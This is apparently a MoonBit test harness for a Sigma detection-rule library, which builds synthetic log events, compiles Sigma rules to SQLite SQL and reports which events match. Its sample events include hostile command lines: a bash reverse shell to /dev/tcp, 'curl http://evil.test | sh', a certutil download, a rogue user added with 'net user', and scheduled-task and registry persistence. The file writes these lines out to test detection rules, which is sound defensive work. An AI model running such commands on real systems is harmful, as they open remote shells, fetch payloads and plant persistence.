///|
fn make_event(
  id : Int32,
  image : String?,
  cmdline : String?,
  user : String?,
  path : String?,
  http_method : String?,
  status : Int32?,
  bytes : Int32?,
  msg : String?,
) -> Json {
  let obj : Map[String, Json] = Map([])
  obj["id"] = Json::number(id.to_double())
  obj["image"] = match image {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  obj["cmdline"] = match cmdline {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  obj["user"] = match user {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  obj["path"] = match path {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  obj["method"] = match http_method {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  obj["status"] = match status {
    Some(n) => Json::number(n.to_double())
    None => Json::null()
  }
  obj["bytes"] = match bytes {
    Some(n) => Json::number(n.to_double())
    None => Json::null()
  }
  obj["msg"] = match msg {
    Some(s) => Json::string(s)
    None => Json::null()
  }
  Json::object(obj)
}

///|
fn main {
  let ps_off0 = @sigma.encode_base64(@sigma.utf8_bytes("powershell -nop"))
  let ps_off1 = @sigma.encode_base64(@sigma.utf8_bytes("xpowershell -nop"))
  let ps_off2 = @sigma.encode_base64(@sigma.utf8_bytes("xxpowershell -nop"))
  let ps_b64_exact = @sigma.encode_base64(@sigma.utf8_bytes("whoami"))
  let events : Array[Json] = [
    make_event(
      1,
      Some("C:\\Windows\\System32\\powershell.exe"),
      Some("powershell.exe -enc " + ps_off0),
      Some("alice"),
      Some("/index"),
      Some("GET"),
      Some(200),
      Some(1024),
      Some("ok"),
    ),
    make_event(
      2,
      Some("C:\\Windows\\System32\\pwsh.exe"),
      Some("pwsh.exe /ENC " + ps_off1),
      Some("bob"),
      Some("/api/login"),
      Some("POST"),
      Some(401),
      Some(256),
      Some("failed login"),
    ),
    make_event(
      3,
      Some("C:\\Windows\\System32\\cmd.exe"),
      Some("cmd.exe \u2013enc " + ps_off2),
      Some("SYSTEM"),
      Some("/admin/panel"),
      Some("GET"),
      Some(403),
      Some(512),
      Some("O'Reilly 50% foo_bar"),
    ),
    make_event(
      4,
      Some("/usr/bin/bash"),
      Some("bash -i >& /dev/tcp/10.0.0.1/4444"),
      Some("root"),
      Some("/export/dump.csv"),
      Some("GET"),
      Some(200),
      Some(250000),
      Some("UNION SELECT password"),
    ),
    make_event(
      5,
      Some("/usr/bin/python3"),
      Some("python3 -c import os"),
      Some("dev"),
      Some("/static/a.js"),
      Some("GET"),
      Some(200),
      Some(4096),
      Some("normal traffic"),
    ),
    make_event(
      6,
      Some("C:\\Tools\\ExactCase.EXE"),
      Some("RunTool Alpha Beta"),
      Some("Admin"),
      Some("/api/v1/users"),
      Some("POST"),
      Some(500),
      Some(1200),
      Some("database timeout"),
    ),
    make_event(
      7,
      Some("C:\\Tools\\exactcase.exe"),
      Some("runtool alpha beta"),
      Some("admin"),
      Some("/api/v2/users"),
      Some("PUT"),
      Some(201),
      Some(800),
      Some("created user"),
    ),
    make_event(
      8,
      None,
      None,
      None,
      Some("/health"),
      Some("GET"),
      Some(200),
      Some(64),
      Some("alive"),
    ),
    make_event(
      9,
      Some("C:\\Windows\\System32\\whoami.exe"),
      Some(ps_b64_exact),
      Some("eve"),
      Some("/search?q=100%"),
      Some("GET"),
      Some(404),
      Some(300),
      Some("literal 100% match_here"),
    ),
    make_event(
      10,
      Some("C:\\Windows\\System32\\certutil.exe"),
      Some("certutil -urlcache -split -f http://bad/a"),
      Some("svc"),
      Some("/download/a"),
      Some("GET"),
      Some(302),
      Some(0),
      Some("redirect"),
    ),
    make_event(
      11,
      Some("C:\\Windows\\explorer.exe"),
      Some("explorer.exe"),
      Some("alice"),
      Some("/home"),
      Some("GET"),
      Some(200),
      Some(1500),
      Some("hello world"),
    ),
    make_event(
      12,
      Some("/bin/curl"),
      Some("curl -s http://evil.test | sh"),
      Some("www-data"),
      Some("/webhook"),
      Some("POST"),
      Some(502),
      Some(70000),
      Some("error 50% fooXbar"),
    ),
    make_event(
      13,
      Some("C:\\app\\node.exe"),
      Some("node server.js"),
      Some("node"),
      Some("/admin/export/data"),
      Some("DELETE"),
      Some(403),
      Some(99999),
      Some("denied"),
    ),
    make_event(
      14,
      Some("C:\\app\\worker.exe"),
      Some("worker --jobs=4"),
      Some("svc_worker"),
      Some("/api/jobs"),
      Some("POST"),
      Some(200),
      Some(100000),
      Some("OR 1=1 probe"),
    ),
    make_event(
      15,
      Some("C:\\Windows\\System32\\net.exe"),
      Some("net user hacker P@ss /add"),
      Some("bob"),
      Some("/docs"),
      Some("GET"),
      Some(200),
      Some(512),
      Some("a*b literal star"),
    ),
    make_event(
      16,
      Some("C:\\Windows\\System32\\net.exe"),
      Some("net user bob"),
      Some("bob"),
      Some("/docs/faq"),
      Some("GET"),
      Some(200),
      Some(2048),
      Some("axxxb no star"),
    ),
    make_event(
      17,
      Some("host-01"),
      Some("ping -c 1 8.8.8.8"),
      Some("ops"),
      Some("/ops"),
      Some("GET"),
      Some(200),
      Some(128),
      Some("ok"),
    ),
    make_event(
      18,
      Some("host-001"),
      Some("ping -c 1 1.1.1.1"),
      Some("ops"),
      Some("/ops"),
      Some("GET"),
      Some(200),
      Some(128),
      Some("ok"),
    ),
    make_event(
      19,
      Some("C:\\Windows\\System32\\schtasks.exe"),
      Some("schtasks /create /tn evil"),
      Some("admin"),
      Some("/api/v1/items"),
      Some("POST"),
      Some(204),
      Some(0),
      None,
    ),
    make_event(
      20,
      Some("C:\\Windows\\System32\\reg.exe"),
      Some("reg add HKLM\\Run"),
      Some("SYSTEM"),
      Some("/admin"),
      Some("GET"),
      Some(400),
      Some(42),
      Some("registry mod"),
    ),
  ]
  let rule_specs : Array[(String, String)] = [
    (
      "endswith_ci", "title: R1\ndetection:\n  sel:\n    image|endswith: '\\powershell.exe'\n  condition: sel",
    ),
    (
      "endswith_list", "title: R2\ndetection:\n  sel:\n    image|endswith:\n      - '\\powershell.exe'\n      - '\\pwsh.exe'\n  condition: sel",
    ),
    (
      "startswith_ci", "title: R3\ndetection:\n  sel:\n    path|startswith: '/admin'\n  condition: sel",
    ),
    (
      "contains_all", "title: R4\ndetection:\n  sel:\n    cmdline|contains|all:\n      - 'net'\n      - '/add'\n  condition: sel",
    ),
    (
      "cased_exact", "title: R5\ndetection:\n  sel:\n    user|cased: 'Admin'\n  condition: sel",
    ),
    (
      "cased_contains", "title: R6\ndetection:\n  sel:\n    cmdline|cased|contains: 'Alpha'\n  condition: sel",
    ),
    (
      "cased_glob", "title: R7\ndetection:\n  sel:\n    image|cased: 'C:\\Tools\\\\*.EXE'\n  condition: sel",
    ),
    (
      "base64_exact", "title: R8\ndetection:\n  sel:\n    cmdline|base64: 'whoami'\n  condition: sel",
    ),
    (
      "base64offset_contains", "title: R9\ndetection:\n  sel:\n    cmdline|base64offset|contains: 'powershell'\n  condition: sel",
    ),
    (
      "windash_contains", "title: R10\ndetection:\n  sel:\n    cmdline|windash|contains: ' -enc '\n  condition: sel",
    ),
    (
      "wildcard_single_char", "title: R11\ndetection:\n  sel:\n    image: 'host-??'\n  condition: sel",
    ),
    (
      "escaped_star_wildcard", "title: R12\ndetection:\n  sel:\n    msg|contains: 'a\\*b'\n  condition: sel",
    ),
    (
      "like_percent_underscore_escape", "title: R13\ndetection:\n  sel:\n    msg|contains: \"O'Reilly 50% foo_bar\"\n  condition: sel",
    ),
    (
      "null_and_exists", "title: R14\ndetection:\n  sel:\n    image: null\n    cmdline|exists: false\n  condition: sel",
    ),
    (
      "exists_true_msg_null", "title: R15\ndetection:\n  sel:\n    image|exists: true\n    msg: null\n  condition: sel",
    ),
    (
      "numeric_range", "title: R16\ndetection:\n  sel:\n    bytes|gte: 70000\n    bytes|lt: 250000\n  condition: sel",
    ),
    (
      "negation_null_safe", "title: R17\ndetection:\n  sel:\n    status|gte: 200\n  flt:\n    user: SYSTEM\n  condition: sel and not flt",
    ),
    (
      "keyword_search", "title: R18\ndetection:\n  kw:\n    - 'UNION SELECT'\n    - 'OR 1=1'\n  condition: kw",
    ),
    (
      "quantifier_1_of", "title: R19\ndetection:\n  s_a:\n    method: DELETE\n  s_b:\n    path|startswith: '/export/'\n  s_c:\n    cmdline|contains: '| sh'\n  condition: 1 of s_*",
    ),
    (
      "quantifier_count_of", "title: R20\ndetection:\n  s_1:\n    status|gte: 400\n  s_2:\n    method: POST\n  s_3:\n    path|startswith: '/api/'\n  condition: 2 of s_*",
    ),
  ]
  let cfg : @sigma.SqlCompilerConfig = {
    dialect: Sqlite,
    table_name: "events",
    field_map: Map([]),
    keyword_columns: ["image", "cmdline", "user", "path", "method", "msg"],
    placeholders: Map([]),
  }
  let rules_json : Array[Json] = []
  for spec in rule_specs {
    let name = spec.0
    let yaml = spec.1
    try {
      let rule = @sigma.parse_rule(yaml)
      let sql = @sigma.compile_to_sql_select(rule, config=cfg)
      let matched_ids : Array[Json] = []
      for i = 0; i < events.length(); i = i + 1 {
        if @sigma.evaluate(rule, events[i]) {
          matched_ids.push(Json::number((i + 1).to_double()))
        }
      }
      let ro : Map[String, Json] = Map([])
      ro["name"] = Json::string(name)
      ro["sql"] = Json::string(sql)
      ro["matched_ids"] = Json::array(matched_ids)
      rules_json.push(Json::object(ro))
    } catch {
      err => {
        println("{\"error\":\"\{err}\"}")
        return
      }
    }
  }
  let root : Map[String, Json] = Map([])
  root["events"] = Json::array(events)
  root["rules"] = Json::array(rules_json)
  println(Json::object(root).stringify())
}
